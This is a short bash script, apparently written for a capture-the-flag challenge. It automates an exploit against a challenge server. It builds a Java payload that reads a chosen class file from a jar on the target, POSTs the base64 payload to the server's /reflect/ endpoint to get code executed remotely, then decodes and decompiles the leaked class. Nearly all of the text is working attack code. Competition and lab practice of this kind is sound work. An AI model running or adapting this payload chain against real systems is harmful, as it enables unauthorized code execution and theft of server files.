#!/bin/bash
# 用法: ./fetchclass.sh <jar文件名> <class条目路径>
# 例:   ./fetchclass.sh random.jar ctf/blueshark/book/KleeBook.class
# 产物: AI-trace/payloads/decomp/<类名>.java
set -e
BASE="/home/shirobana/web/小蓝鲨的挑战"
T="$BASE/AI-trace"
JAR="$1"
ENTRY="$2"
sed "s#static final String JAR = .*#static final String JAR = \"/opt/bookshop/$JAR\";#; s#static final String ENTRY = .*#static final String ENTRY = \"$ENTRY\";#" "$T/codes/ZipRead.java" | sed 's/public class ZipRead/public class ZRRun/' > "$T/codes/ZRRun.java"
cd "$BASE"
javac -cp orginals/latch.jar -d "$T/classes" "$T/codes/ZRRun.java"
java -cp "$T/classes":orginals/latch.jar Gen "$T/classes/ZRRun.class" > "$T/payloads/payload_zr.txt"
curl -sS -m 20 -X POST --data-urlencode "b64@$T/payloads/payload_zr.txt" http://challenge.imxbt.cn:30229/reflect/ -o "$T/payloads/zr.b64"
base64 -d "$T/payloads/zr.b64" > "$T/payloads/$(basename $ENTRY .class).class"
mkdir -p "$T/payloads/decomp"
java -jar /home/shirobana/web/cfr.jar "$T/payloads/$(basename $ENTRY .class).class" --outputdir "$T/payloads/decomp" 2>/dev/null
echo "OK: $T/payloads/decomp/$(basename $ENTRY .class).java"
